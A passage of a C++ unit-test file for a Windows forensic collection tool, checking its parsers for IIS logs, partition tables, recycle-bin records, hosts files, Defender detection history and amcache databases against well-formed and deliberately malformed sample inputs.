	check(s.logFolders.size() == 3 && s.logFolders[0] == drive + L"\\inetpub\\logs\\LogFiles" && s.logFolders[1] == L"D:\\weblogs"
	      && s.logFolders[2] == drive + L"\\Windows\\System32\\LogFiles\\HTTPERR",
	      "IIS: each logs' directory once, and HTTP.sys's");
	check(parseIisConfiguration(L"<configuration/>", L"x").sites.empty() && parseIisConfiguration(L"<notIis/>", L"x").sites.empty()
	      && iisSources(IisConfiguration{}).logFolders.size() == 2,
	      "IIS: nothing from another document; the defaults without a configuration");

	const std::vector<W3cLogEntry> e = parseIisLog(
		L"#Software: Microsoft Internet Information Services 10.0\r\n#Version: 1.0\r\n#Date: 2026-10-31 10:00:00\r\n"
		L"#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken\r\n"
		L"2026-10-31 10:00:01 ::1 GET /wac.htm wac=token 80 - ::1 Mozilla/5.0+(Windows) - 200 0 0 12\r\n",
		L"C:\\inetpub\\logs\\LogFiles\\W3SVC1\\u_ex261031.log");
	FILETIME expected;
	check(e.size() == 1 && e[0].zone == W3cTime::Utc && iso8601UtcToFiletime(L"2026-10-31T10:00:01Z", expected)
	      && value(e[0].time) == value(expected),
	      "IIS log: the date in UTC, IIS writing no #Time Format:");
	auto field = [](const W3cLogEntry& x, const wchar_t* key) {
		for (const auto& [k, v] : x.fields) if (k == key) return v;
		return std::wstring();
	};
	check(e.size() == 1 && field(e[0], L"UriStem") == L"/wac.htm" && field(e[0], L"UriQuery") == L"wac=token"
	      && field(e[0], L"ClientAddress") == L"::1" && field(e[0], L"UserAgent") == L"Mozilla/5.0+(Windows)"
	      && field(e[0], L"Status") == L"200" && field(e[0], L"TimeTakenMs") == L"12" && field(e[0], L"UserName").empty(),
	      "IIS log: the request's fields by their JSON key, as written");
	const std::vector<W3cLogEntry> refused = parseIisLog(
		L"#Software: Microsoft HTTP API 2.0\r\n#Version: 1.0\r\n"
		L"#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri streamid sc-status s-siteid s-reason s-queuename\r\n"
		L"2026-10-31 10:00:02 10.0.0.9 50000 10.0.0.1 80 HTTP/1.1 GET /x - 400 - BadRequest -\r\n", L"x");
	check(refused.size() == 1 && field(refused[0], L"Reason") == L"BadRequest" && field(refused[0], L"ClientPort") == L"50000",
	      "HTTPERR: HTTP.sys's fields");
}

void partitionTables() {
	auto put32 = [](std::vector<uint8_t>& b, size_t at, uint32_t v) { for (int i = 0; i < 4; ++i) b[at + i] = (uint8_t)(v >> (8 * i)); };
	auto put64 = [](std::vector<uint8_t>& b, size_t at, uint64_t v) { for (int i = 0; i < 8; ++i) b[at + i] = (uint8_t)(v >> (8 * i)); };
	// An MBR as Windows 7 writes it: a 100 MB active NTFS partition, then the system.
	std::vector<uint8_t> mbr(512);
	mbr[510] = 0x55; mbr[511] = 0xAA;
	put32(mbr, 440, 0x1A2B3C4D);
	mbr[446] = 0x80; mbr[446 + 4] = 0x07; put32(mbr, 446 + 8, 2048); put32(mbr, 446 + 12, 204800);
	mbr[462 + 4] = 0x07; put32(mbr, 462 + 8, 206848); put32(mbr, 462 + 12, 1000000);
	PartitionTable t = parsePartitionTable(mbr.data(), mbr.size());
	check(t.style == L"MBR" && t.diskId == L"1A2B3C4D" && t.sectorSize == 0 && t.partitions.size() == 2,
	      "partition table: an MBR, its signature, its two primary partitions");
	check(t.partitions.size() == 2 && t.partitions[0].active && !t.partitions[1].active && t.partitions[0].type == L"0x07"
	      && t.partitions[1].firstSector == 206848 && t.partitions[1].sectors == 1000000 && t.partitions[1].index == 2,
	      "partition table: an MBR entry's type, boot flag, first sector and length");
	// A GPT at 512 bytes per sector: an EFI system partition and a basic data one, 128 entries of 128 bytes.
	std::vector<uint8_t> gpt(34 * 512);
	gpt[510] = 0x55; gpt[511] = 0xAA; gpt[446 + 4] = 0xEE;
	memcpy(gpt.data() + 512, "EFI PART", 8);
	for (int i = 0; i < 16; ++i) gpt[512 + 56 + i] = (uint8_t)(0x10 + i);
	put64(gpt, 512 + 72, 2); put32(gpt, 512 + 80, 128); put32(gpt, 512 + 84, 128);
	const uint8_t esp[16] = { 0x28, 0x73, 0x2A, 0xC1, 0x1F, 0xF8, 0xD2, 0x11, 0xBA, 0x4B, 0x00, 0xA0, 0xC9, 0x3E, 0xC9, 0x3B };
	memcpy(gpt.data() + 1024, esp, 16); gpt[1024 + 16] = 1;
	put64(gpt, 1024 + 32, 2048); put64(gpt, 1024 + 40, 206847);
	const std::wstring name = L"EFI system partition";
	for (size_t i = 0; i < name.size(); ++i) gpt[1024 + 56 + 2 * i] = (uint8_t)name[i];
	gpt[1152] = 0xA2; gpt[1152 + 16] = 2;
	put64(gpt, 1152 + 32, 239616); put64(gpt, 1152 + 40, 239615 + 5000000);
	t = parsePartitionTable(gpt.data(), gpt.size());
	check(t.style == L"GPT" && t.sectorSize == 512 && t.diskId == L"{13121110-1514-1716-1819-1A1B1C1D1E1F}" && t.partitions.size() == 2,
	      "partition table: a GPT behind its protective MBR, its disk GUID, its used entries only");
	check(t.partitions.size() == 2 && t.partitions[0].efiSystem && t.partitions[0].name == name && t.partitions[0].sectors == 204800
	      && !t.partitions[1].efiSystem && t.partitions[1].index == 2 && t.partitions[1].firstSector == 239616,
	      "partition table: the EFI system partition told by its type GUID, its name and length");
	std::vector<uint8_t> forged = gpt;
	put32(forged, 512 + 84, 64);
	check(parsePartitionTable(forged.data(), forged.size()).partitions.empty(), "partition table: an entry size under 128 refused");
	forged = gpt;
	put64(forged, 512 + 72, 1000000);
	check(parsePartitionTable(forged.data(), forged.size()).partitions.empty(), "partition table: entries said past the bytes refused");
	/* A USB key formatted whole in FAT32, as the harness's: its boot sector at
	   sector 0, whose BPB bytes read as entries gave partitions at random. */
	std::vector<uint8_t> key(512);
	key[0] = 0xEB; key[1] = 0x58; key[2] = 0x90;
	memcpy(key.data() + 3, "MSDOS5.0", 8);
	memcpy(key.data() + 82, "FAT32   ", 8);
	for (size_t i = 446; i < 510; ++i) key[i] = (uint8_t)(0x41 + i % 26);
	key[510] = 0x55; key[511] = 0xAA;
	t = parsePartitionTable(key.data(), key.size());
	check(t.style == L"Volume" && t.partitions.empty() && t.diskId.empty(), "partition table: a disk formatted whole, no partition made up");
	key[82] = 'X';
	check(parsePartitionTable(key.data(), key.size()).style.empty(), "partition table: neither a table nor a volume, nothing");
	check(parsePartitionTable(gpt.data(), 1100).partitions.empty() && parsePartitionTable(gpt.data(), 300).style.empty(),
	      "partition table: an entry cut by the end of the bytes not read; fewer than a sector, no table");
}

void cmTraceLog() {
	/* Two messages as the Intune Management Extension writes them, the first
	   on two lines; one with a bias after its time; one cut short. */
	const std::vector<IntuneLogEntry> e = parseCmTraceLog(
		L"<![LOG[[Win32App] Downloading app\r\nsecond line]LOG]!><time=\"15:01:02.1234567\" date=\"10-24-2026\" "
		L"component=\"IntuneManagementExtension\" context=\"\" type=\"1\" thread=\"12\" file=\"\">\r\n"
		L"<![LOG[Script ran]LOG]!><time=\"09:00:00.000+300\" date=\"1-2-2026\" component=\"AgentExecutor\" context=\"\" type=\"3\" thread=\"7\" file=\"x.cs\">\r\n"
		L"<![LOG[cut short", L"C:\\ProgramData\\Microsoft\\IntuneManagementExtension\\Logs\\IntuneManagementExtension.log");
	check(e.size() == 2, "CMTrace: two whole messages, the one cut short left out");
	if (e.size() != 2) return;
	FILETIME expected;
	check(e[0].message == L"[Win32App] Downloading app\r\nsecond line" && e[0].component == L"IntuneManagementExtension"
	      && e[0].thread == L"12" && e[0].type == L"1" && e[0].context.empty() && e[0].line == 1,
	      "CMTrace: a message on two lines, its attributes, its first line");
	check(iso8601UtcToFiletime(L"2026-10-24T15:01:02.1234567Z", expected) && value(e[0].timeLocal) == value(expected) && !e[0].hasBias,
	      "CMTrace: the local date read, month first, to the 100 ns");
	check(e[1].line == 3 && e[1].hasBias && e[1].biasMinutes == 300 && e[1].sourceFile == L"x.cs"
	      && iso8601UtcToFiletime(L"2026-01-02T09:00:00.000Z", expected) && value(e[1].timeLocal) == value(expected),
	      "CMTrace: a bias after the time read apart, a one-digit month and day");
}

void internetShortcut() {
	// As Internet Explorer writes it: a property section, then [InternetShortcut].
	check(internetShortcutUrl("[{000214A0-0000-0000-C000-000000000046}]\r\nProp3=19,11\r\n[InternetShortcut]\r\nIDList=\r\nURL=https://example.com/a%20b\r\n")
	      == "https://example.com/a%20b", "url: the URL= of [InternetShortcut], wherever the section lies");
	check(internetShortcutUrl("[InternetShortcut]\nURL=http://x/\n") == "http://x/", "url: the plain form, LF line ends");
	check(internetShortcutUrl("[Other]\r\nURL=http://not-this/\r\n").empty() && internetShortcutUrl("").empty(),
	      "url: a URL= outside [InternetShortcut], or none, gives nothing");
}

void setupapi() {
	const std::vector<SetupApiSection> s = parseSetupApiLog(
		L"[Device Install Log]\r\n"
		L">>>  [Device Install (Hardware initiated) - USB\\VID_0781&PID_5567\\4C530001]\r\n"
		L">>>  Section start 2023/05/12 10:11:12.345\r\n"
		L"     dvi: ...\r\n"
		L"<<<  Section end 2023/05/12 10:11:13.456\r\n"
		L"<<<  [Exit status: SUCCESS]\r\n"
		L">>>  [Setup Import Driver Package]\r\n"
		L">>>  Section start 2023/02/31 00:00:00.000\r\n", L"C:\\Windows\\INF\\setupapi.dev.log");
	check(s.size() == 2, "setupapi: 2 sections");
	if (s.size() == 2) {
		check(s[0].operation == L"Device Install (Hardware initiated)" && s[0].subject == L"USB\\VID_0781&PID_5567\\4C530001",
		      "setupapi: operation and subject split at \" - \"");
		check(s[0].line == 2 && s[0].exitStatus == L"SUCCESS", "setupapi: line and exit status");
		FILETIME expected;
		check(parseSetupApiDate(L"2023/05/12 10:11:12.345", expected) && value(s[0].startLocal) == value(expected),
		      "setupapi: start date read");
		check(value(s[0].endLocal) - value(s[0].startLocal) == 11110000ULL, "setupapi: end 1.111 s after the start");
		check(s[1].operation == L"Setup Import Driver Package" && s[1].subject.empty(), "setupapi: a title without a subject");
		check(value(s[1].startLocal) == 0, "setupapi: 31 February is not a date");
	}
	FILETIME f;
	check(!parseSetupApiDate(L"2023-05-12 10:11:12", f) && !parseSetupApiDate(L"2023/05/1", f), "setupapi: malformed dates refused");
}

void recycleBin() {
	const uint64_t deleted = 133280000000000000ULL;
	// Version 2, "C:\Users\a\evil.exe" (19 characters + the zero).
	std::vector<uint8_t> v2;
	put64(v2, 2); put64(v2, 12345); put64(v2, deleted);
	v2.push_back(20); v2.push_back(0); v2.push_back(0); v2.push_back(0);
	putWide(v2, L"C:\\Users\\a\\evil.exe"); v2.push_back(0); v2.push_back(0);
	RecycledFile r;
	check(parseRecycleBinIndex(v2, r) && r.version == 2 && r.size == 12345 && value(r.deletedUtc) == deleted
	      && r.originalPath == L"C:\\Users\\a\\evil.exe", "recycle bin: version 2 read");
	// A length that lies: 10,000 characters announced, the file holds 19. Bounded by the file.
	std::vector<uint8_t> lying = v2;
	lying[24] = 0x10; lying[25] = 0x27;
	RecycledFile l;
	check(parseRecycleBinIndex(lying, l) && l.originalPath == L"C:\\Users\\a\\evil.exe", "recycle bin: announced length bounded by the file");
	// Version 1: 520 bytes of path, zero-padded.
	std::vector<uint8_t> v1;
	put64(v1, 1); put64(v1, 7); put64(v1, deleted);
	putWide(v1, L"D:\\doc.txt");
	v1.resize(24 + 520, 0);
	RecycledFile o;
	check(parseRecycleBinIndex(v1, o) && o.version == 1 && o.originalPath == L"D:\\doc.txt", "recycle bin: version 1 read");
	// Truncated, unknown version: refused.
	RecycledFile t;
	check(!parseRecycleBinIndex(std::vector<uint8_t>(v1.begin(), v1.begin() + 100), t), "recycle bin: truncated version 1 refused");
	check(!parseRecycleBinIndex(std::vector<uint8_t>(v2.begin(), v2.begin() + 20), t), "recycle bin: truncated header refused");
	std::vector<uint8_t> v3 = v2; v3[0] = 3;
	RecycledFile unknown;
	check(parseRecycleBinIndex(v3, unknown) && unknown.unsupportedFormat && unknown.version == 3 && unknown.originalPath.empty()
	      && unknown.size == 0, "recycle bin: a version without decoder is declared unsupported, and nothing of it is read");
	std::vector<uint8_t> wide = v2; wide[4] = 1;   // version 0x1'00000002: not version 2
	RecycledFile aliased;
	check(parseRecycleBinIndex(wide, aliased) && aliased.unsupportedFormat, "recycle bin: a 64-bit version taken for its low half");
	check(!o.unsupportedFormat && !r.unsupportedFormat, "recycle bin: version 1 or 2 declared unsupported");
}

void hosts() {
	const std::vector<HostsEntry> e = parseHostsFile(
		L"# Copyright (c) 1993-2009 Microsoft Corp.\r\n#\r\n\r\n"
		L"127.0.0.1\tupdate.vendor.com   av.vendor.com # blocked\r\n"
		L"  10.1.2.3 intranet\r\n   # 1.2.3.4 commented\r\n");
	check(e.size() == 2, "hosts: 2 entries, comments and blank lines left out");
	check(e.size() == 2 && e[0].address == L"127.0.0.1" && e[0].names.size() == 2 && e[0].names[1] == L"av.vendor.com"
	      && e[0].line == 4, "hosts: address, names separated by tabs and spaces, the comment cut");
	check(e.size() == 2 && e[1].address == L"10.1.2.3" && e[1].line == 5, "hosts: leading blanks");
	/* A file past the bound is read whole or not at all: cut at 16 MiB, the
	   redirections a padded file hides at its end were lost without a word. */
	const std::filesystem::path root = std::filesystem::temp_directory_path() / L"wac-hosts-test";
	std::error_code ec;
	std::filesystem::remove_all(root, ec);
	const std::wstring mountpoint = conf.mountpoint;
	conf.mountpoint = (root / L"mount").wstring();
	const std::filesystem::path file = extractedPath(conf.systemDrive + L"\\Windows\\System32\\drivers\\etc\\hosts");
	std::filesystem::create_directories(file.parent_path(), ec);
	std::ofstream(file, std::ios::binary) << std::string(16 * 1024 * 1024, ' ') << "\r\n6.6.6.6 bank.invalid\r\n";
	HostsFile padded;
	check(padded.getData() == HRESULT_FROM_WIN32(ERROR_FILE_TOO_LARGE), "hosts: a file past 16 MiB reported, not read cut short");
	conf.mountpoint = mountpoint;
	std::filesystem::remove_all(root, ec);
}

void errorReport() {
	ErrorReport r;
	check(parseErrorReport(L"Version=1\r\nEventType=APPCRASH\r\nEventTime=133280000000000000\r\n"
	                       L"Sig[1].Name=Application Version\r\nSig[0].Name=Application Name\r\n"
	                       L"Sig[0].Value=evil.exe\r\nSig[1].Value=1.0.0.0\r\nAppPath=C:\\Temp\\evil.exe\r\n", r),
	      "error report: read");
	check(value(r.eventTimeUtc) == 133280000000000000ULL, "error report: EventTime, a decimal FILETIME");
	check(r.signature.size() == 2 && r.signature[0].first == L"Application Name" && r.signature[0].second == L"evil.exe"
	      && r.signature[1].second == L"1.0.0.0", "error report: signature ordered by index, whatever the file's order");
	check(r.values.size() == 8, "error report: every value kept");
	ErrorReport bad;
	check(!parseErrorReport(L"not a report\r\n", bad), "error report: no Key=Value refused");
	ErrorReport huge;
	check(parseErrorReport(L"EventTime=99999999999999999999\r\n", huge) && value(huge.eventTimeUtc) == 0,
	      "error report: an EventTime of 20 digits past 2^64 gives no date, not an exception");
	ErrorReport date;
	parseErrorReport(L"EventTime=12x4\r\n", date);
	check(value(date.eventTimeUtc) == 0, "error report: a non-numeric EventTime is not a date");
}

void defender() {
	const std::vector<DefenderLogLine> l = parseDefenderLog(
		L"2023-05-12T10:11:12.345Z Engine:Detected threat\r\n\r\nno date here  \r\n2023-05-12T10:11:13Z done\r\n");
	check(l.size() == 3, "defender: 3 lines, the blank one left out");
	FILETIME expected;
	check(l.size() == 3 && iso8601UtcToFiletime(L"2023-05-12T10:11:12.345Z", expected) && value(l[0].timeUtc) == value(expected),
	      "defender: date with milliseconds read");
	check(l.size() == 3 && value(l[1].timeUtc) == 0 && l[1].text == L"no date here" && l[1].line == 3,
	      "defender: a line without a date kept, trailing blanks removed");
	check(l.size() == 3 && value(l[2].timeUtc) != 0, "defender: date without fraction read");
	FILETIME f;
	check(!parseDefenderDate(L"2023-05-12T10:11:12.345 local", f), "defender: a date without Z is not taken");
}

//! Appends a DetectionHistory field: size, type, value, aligned on 8 bytes.
void putField(std::vector<uint8_t>& b, uint32_t type, const std::vector<uint8_t>& value) {
	const uint32_t size = (uint32_t)value.size();
	for (int i = 0; i < 4; ++i) b.push_back((uint8_t)(size >> (8 * i)));
	for (int i = 0; i < 4; ++i) b.push_back((uint8_t)(type >> (8 * i)));
	b.insert(b.end(), value.begin(), value.end());
	while (b.size() % 8) b.push_back(0);
}
std::vector<uint8_t> wide(const std::wstring& s) { std::vector<uint8_t> v; putWide(v, s); v.push_back(0); v.push_back(0); return v; }
std::vector<uint8_t> number32(uint32_t n) { std::vector<uint8_t> v; for (int i = 0; i < 4; ++i) v.push_back((uint8_t)(n >> (8 * i))); return v; }
std::vector<uint8_t> number64(uint64_t n) { std::vector<uint8_t> v; put64(v, n); return v; }

/*! Defender: the quarantine key against an entry header Defender wrote in the
 *  test VM (its lengths come out), then a DetectionHistory and an entry built
 *  as the reference showed them, and their hostile variants. */
void defenderHistory() {
	// First 0x3C bytes of Entries\{80008A1B-0000-0000-9243-05FA81693319}, EICAR, 2026-09-30.
	const uint8_t header[0x3C] = {
		0xD3, 0x45, 0xC5, 0x99, 0x92, 0xFD, 0xDF, 0x68, 0xC2, 0xF9, 0x91, 0xC7, 0x81, 0xFA, 0xFC, 0x90,
		0x8A, 0xA2, 0xAD, 0xB3, 0x68, 0x34, 0x03, 0x9C, 0x16, 0x61, 0xBC, 0xC2, 0xF0, 0xE8, 0xCA, 0xE7,
		0xF1, 0xFF, 0xA3, 0x02, 0x72, 0x58, 0x32, 0xB2, 0x7E, 0xDB, 0xEF, 0xE0, 0x84, 0xBC, 0xBB, 0x0F,
		0xED, 0x84, 0x08, 0xFD, 0x11, 0x35, 0xA6, 0xAC, 0x3E, 0x10, 0xD3, 0x5E };
	const std::vector<uint8_t> clear = defenderDecrypt(header, sizeof header);
	check(clear[0x28] == 0x4E && clear[0x2C] == 0xF8 && clear[0x29] == 0 && clear[0x2D] == 0,
	      "quarantine key: the lengths Defender wrote (0x4E, 0xF8) do not come out");

	// DetectionHistory, Magic.Version 1.2, one file resource.
	const uint8_t guid[16] = { 0xD4, 0xF3, 0x7F, 0xC6, 0x8C, 0xCF, 0x6E, 0x49, 0x82, 0x78, 0x4E, 0x6C, 0x68, 0x2A, 0xAA, 0x69 };
	const uint8_t entry[16] = { 0x1B, 0x8A, 0x00, 0x80, 0, 0, 0, 0, 0x92, 0x43, 0x05, 0xFA, 0x81, 0x69, 0x33, 0x19 };
	std::vector<uint8_t> dh;
	putField(dh, 0x08, number64(0x80008A1B));
	putField(dh, 0x1E, std::vector<uint8_t>(guid, guid + 16));
	putField(dh, 0x15, wide(L"Magic.Version:1.2"));
	putField(dh, 0x15, wide(L"Virus:DOS/EICAR_Test_File"));
	for (uint32_t n : { 0u, 5u, 42u, 110u }) putField(dh, 0x06, number32(n));
	putField(dh, 0x15, wide(L"Magic.Version:1.2"));
	putField(dh, 0x15, wide(L"file"));
	putField(dh, 0x15, wide(L"C:\\wactest\\eicar\\wac-eicar.com"));
	// The bag as Windows 11 writes it: a 20-byte header (version 1, its own
	// size, the lengths), then the properties' length and the properties.
	const std::wstring name = L"ThreatTrackingStartTime";
	const std::vector<uint8_t> nameBytes = wide(name);
	std::vector<uint8_t> properties = number32((uint32_t)nameBytes.size());
	properties.insert(properties.end(), nameBytes.begin(), nameBytes.end());
	for (uint8_t b : number32(4)) properties.push_back(b);
	put64(properties, 0x01DD50978AB992EBULL);
	const uint32_t propertiesLength = (uint32_t)properties.size() + 4;
	std::vector<uint8_t> bag;
	for (uint32_t n : { 1u, 20u, propertiesLength, propertiesLength + 20, 0u, propertiesLength })
		for (uint8_t b : number32(n)) bag.push_back(b);
	bag.insert(bag.end(), properties.begin(), properties.end());
	putField(dh, 0x28, bag);
	putField(dh, 0x0A, number64(0x01DD5097915F0F1AULL));
	putField(dh, 0x1E, std::vector<uint8_t>(entry, entry + 16));
	putField(dh, 0x06, number32(1));
	putField(dh, 0x06, number32(2));
	putField(dh, 0x15, wide(L"NT AUTHORITY\\SYSTEM"));
	putField(dh, 0x06, number32(3));
	putField(dh, 0x15, wide(L"C:\\Windows\\System32\\cmd.exe"));
	for (uint32_t n : { 3u, 1u, 0u }) putField(dh, 0x06, number32(n));
	putField(dh, 0x0A, number64(0x01DD50978ABA0B12ULL));
	DefenderDetection d;
	check(parseDetectionHistory(dh, d), "DetectionHistory: a well-formed file refused");
	check(d.threatId == 0x80008A1B && d.detectionId == L"{C67FF3D4-CF8C-496E-8278-4E6C682AAA69}"
	      && d.threatName == L"Virus:DOS/EICAR_Test_File", "DetectionHistory: threat and detection identifiers");
	check(d.severityKnown && d.severityId == 5 && d.categoryKnown && d.categoryId == 42, "DetectionHistory: severity and category");
	check(d.resources.size() == 1 && d.resources[0].type == L"file" && d.resources[0].path == L"C:\\wactest\\eicar\\wac-eicar.com",
	      "DetectionHistory: the resource");
	check(d.quarantineEntryId == L"{80008A1B-0000-0000-9243-05FA81693319}" && d.executionStatusKnown && d.executionStatusId == 1
	      && d.domainUser == L"NT AUTHORITY\\SYSTEM" && d.processName == L"C:\\Windows\\System32\\cmd.exe",
	      "DetectionHistory: quarantine entry, execution status, account and process by their position");
	check(value(d.initialDetectionUtc) == 0x01DD50978ABA0B12ULL, "DetectionHistory: InitialDetectionTime at +9");
	check(d.threatTracking.size() == 1 && d.threatTracking[0].name == name, "DetectionHistory: the named bag");
	// The bag as Defender 4.18.1807 writes it (Server 2019): no header, the
	// properties' length first — the bag's own.
	std::vector<uint8_t> bag2019 = number32(propertiesLength);
	bag2019.insert(bag2019.end(), properties.begin(), properties.end());
	std::vector<DetectionProperty> tracking2019;
	parseBag(bag2019, tracking2019);
	check(tracking2019.size() == 1 && tracking2019[0].name == name, "DetectionHistory: the bag without header (Server 2019)");
	std::vector<uint8_t> noLength(bag2019.begin() + 4, bag2019.end());
	std::vector<DetectionProperty> none;
	parseBag(noLength, none);
	check(none.empty(), "DetectionHistory: a bag whose length matches no layout read anyway");
	{
		/* B-081: an inventory database of Windows 11 26300, as the test VM's
		   InventoryApplication.db and InventoryApplicationFile.db lay it out
		   (2026-11-14): a table "<Name>_N", Metadata_N beside it. */
		check(inventoryTableName(L"InventoryApplication_0") == L"InventoryApplication"
		      && inventoryTableName(L"InventoryDevicePnp_2") == L"InventoryDevicePnp"
		      && inventoryTableName(L"InventoryMiscellaneousUUPInfo") == L"InventoryMiscellaneousUUPInfo"
		      && inventoryTableName(L"Metadata_0").empty() && inventoryTableName(L"Inventory_x").size() == 11,
		      "amcache: an inventory table's name without its suffix; other tables left out");
		const std::filesystem::path root = std::filesystem::temp_directory_path() / L"wac-inventory-test";
		std::error_code ec;
		std::filesystem::remove_all(root, ec);
		std::filesystem::create_directories(root, ec);
		conf._outputDir = (root / L"output").wstring();   // SqliteDatabase copies the base into its working folder
		const std::filesystem::path db = root / L"Inventory.db";
		sqlite3* writer = nullptr;
		sqlite3_open_v2(encodeText(db.wstring()).c_str(), &writer, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE, nullptr);
		sqlite3_exec(writer,
			"CREATE TABLE InventoryApplication_0 (ItemKey TEXT PRIMARY KEY, \"ProgramId\" TEXT, \"Name\" TEXT, \"InstallDate\" TEXT,"
			" \"UserSid\" TEXT, \"LastModified\" INTEGER DEFAULT 0);"
			"INSERT INTO InventoryApplication_0 VALUES('0000a4a5', '0000a4a5', 'WAC witness', '11/13/2026 17:00:00', '', 134390627729655477);"
			"CREATE TABLE InventoryApplicationFile_0 (ItemKey TEXT PRIMARY KEY, \"FileId\" TEXT, \"LowerCaseLongPath\" TEXT,"
			" \"Size\" INTEGER, \"LastModified\" INTEGER);"
			"INSERT INTO InventoryApplicationFile_0 VALUES('wac.exe|1', '0000b68764138e0fbce95c439b98f701a240b8cbd96e',"
			" 'c:\\wactest\\wac.exe', 40000000, NULL);"
			"CREATE TABLE Metadata_0 (Name TEXT PRIMARY KEY, Value TEXT);"
			"INSERT INTO Metadata_0 VALUES('ProviderSyncId', '{46e84e78}');",
			nullptr, nullptr, nullptr);
		sqlite3_close(writer);
		std::vector<AmcacheEntry> inventory;
		const HRESULT read = readInventoryDatabase(db.wstring(), L"C:\\Windows\\AppCompat\\Programs\\Inventory.db", inventory);
		// Found by their table: the tables are read in sqlite_master's name order.
		auto entryOf = [&](const wchar_t* table, bool withTable) {
			for (const AmcacheEntry& e : inventory) if (e.table == table) return e.toJson(withTable);
			return Json::obj();
		};
		const Json program = entryOf(L"InventoryApplication", true);
		const Json file = entryOf(L"InventoryApplicationFile", false);
		auto field = [](const Json& o, const wchar_t* k) { const Json* v = o.find(k); return v ? v->text() : std::wstring(L"<absent>"); };
		if (read != ERROR_SUCCESS || inventory.size() != 2)   // said, so that a failure tells its cause
			wprintf(L"  inventory database: read 0x%08lX, %zu entry(ies)\n", (unsigned long)read, inventory.size());
		else
			wprintf(L"  inventory database read: %ls\n  %ls\n", program.dump().c_str(), file.dump().c_str());
		check(read == ERROR_SUCCESS && inventory.size() == 2 && field(program, L"Table") == L"InventoryApplication"
		      && field(program, L"KeyName") == L"0000a4a5" && field(program, L"InventoryDatabase") == L"Inventory.db"
		      && field(program, L"Name") == L"WAC witness" && field(program, L"UserSid") == L"<absent>"
		      && field(program, L"LastModifiedUtc") == L"2026-11-13T16:59:32.9655477Z"
		      && field(program, L"InstallDateUtc").compare(0, 4, L"2026") == 0,
		      "amcache: a program of an inventory database, named and converted as the hive's");
		check(field(file, L"AmcacheSha1") == L"b68764138e0fbce95c439b98f701a240b8cbd96e"
		      && field(file, L"LongPath") == L"c:\\wactest\\wac.exe" && field(file, L"AmcacheSha1CoversBytes") == L"31457280"
		      && field(file, L"LastModifiedUtc") == L"<absent>",
		      "amcache: an executable of an inventory database: SHA-1 from FileId, its path, the bytes it covers; NULL left out");
		std::filesystem::remove_all(root, ec);

		/* The hive and a database both holding an executable (Windows 11
		   26300: the hive its ProgramId and SHA-1, the database the rest):
		   one object. A hive-only entry stays; two sources that disagree stay two. */
		auto make = [](const std::wstring& key, const std::wstring& database, const std::wstring& sha1) {
			AmcacheEntry e;
			e.table = L"InventoryApplicationFile";
			e.keyName = key;
			e.database = database;
			e.values.emplace_back(L"ProgramId", Json::str(L"0000f519"));
			e.values.emplace_back(L"AmcacheSha1", Json::str(sha1));
			if (database.empty()) e.keyLastWriteUtc = filetimeFromTicks(134390627729655477ULL);
			else e.values.emplace_back(L"LongPath", Json::str(L"c:\\windows\\" + key.substr(0, key.find(L'|'))));
			return e;
		};
		std::vector<AmcacheEntry> both = { make(L"a.exe|1", L"", L"aa"), make(L"a.exe|1", L"InventoryApplicationFile.db", L"aa"),
		                                   make(L"hive.exe|2", L"", L"bb"),
		                                   make(L"c.exe|3", L"", L"cc"), make(L"c.exe|3", L"InventoryApplicationFile.db", L"cd") };
		mergeInventorySources(both);
		size_t aCount = 0;
		Json merged = Json::obj();
		for (const AmcacheEntry& e : both)
			if (e.keyName == L"a.exe|1") { ++aCount; merged = e.toJson(false); }
		check(both.size() == 4 && aCount == 1 && field(merged, L"LongPath") == L"c:\\windows\\a.exe"
		      && field(merged, L"KeyLastWriteTimeUtc") == L"2026-11-13T16:59:32.9655477Z"
		      && field(merged, L"InventoryDatabase") == L"InventoryApplicationFile.db" && field(merged, L"AmcacheSha1") == L"aa",
		      "amcache: the hive's entry merged into the database's (its key time joins); hive-only kept; disagreeing sources both kept");
	}
	{
		/* B-079: a volume cited by its device (BAM, SRUM) or its GUID, on its
		   letter; HarddiskVolume3 is not HarddiskVolume31; a volume not
		   observed stays as cited. */
		RunningMachine::Volume c, d;
		c.mountPoint = L"C:"; c.deviceName = L"\\Device\\HarddiskVolume3"; c.guid = L"{5e0a1b2c-0000-0000-0000-100000000000}";
		d.mountPoint = L"D:"; d.deviceName = L"\\Device\\HarddiskVolume31";
		const std::vector<RunningMachine::Volume> volumes = { c, d };
		check(onDriveLetterAmong(L"\\Device\\HarddiskVolume3\\Windows\\System32\\cmd.exe", volumes) == L"C:\\Windows\\System32\\cmd.exe"
		      && onDriveLetterAmong(L"\\device\\harddiskvolume31\\Tools\\x.exe", volumes) == L"D:\\Tools\\x.exe"
		      && onDriveLetterAmong(L"\\\\?\\Volume{5e0a1b2c-0000-0000-0000-100000000000}\\Users", volumes) == L"C:\\Users"
		      && onDriveLetterAmong(L"\\Device\\HarddiskVolume9\\a.exe", volumes) == L"\\Device\\HarddiskVolume9\\a.exe",
		      "running machine: a volume cited by its device or its GUID on its letter, an unknown one as cited (B-079)");

		// The Context: an empty one is not emitted; members without value neither.
		Json none = Json::obj();
		addContext(none, RecordContext());
		RecordContext context;
		context.kind = ContextKind::Execution;
		context.subject.path = L"C:\\Windows\\System32\\cmd.exe";
		context.subject.sha256 = L"ab";
		ContextObject loaded;
		loaded.role = L"LoadedFile";
		loaded.path = L"C:\\Windows\\System32\\kernel32.dll";
		context.related = { loaded, ContextObject() };
		context.actor.sid = L"S-1-5-21-1-2-3-1000";
		context.actor.process.pid = 0;
		context.actor.process.pidKnown = true;
		context.evidence = L"C:\\Windows\\Prefetch\\CMD.EXE-0BD30981.pf";
		Json record = Json::obj();
		addContext(record, context);
		const std::wstring text = record.dump();
		check(none.dump().find(L"Context") == std::wstring::npos
		      && text.find(L"\"Kind\": \"Execution\"") != std::wstring::npos
		      && text.find(L"\"Role\": \"LoadedFile\"") != std::wstring::npos
		      && text.find(L"\"Pid\": 0") != std::wstring::npos
		      && text.find(L"\"How\"") == std::wstring::npos && text.find(L"\"Md5\"") == std::wstring::npos
		      && text.find(L"\"Evidence\"") != std::wstring::npos && record.find(L"Context")->find(L"Related")->size() == 1,
		      "context: what is said written, nothing empty, a pid of 0 kept when known (B-079)");

		/* B-085: a known folder on its real folder — System32 and SysWOW64,
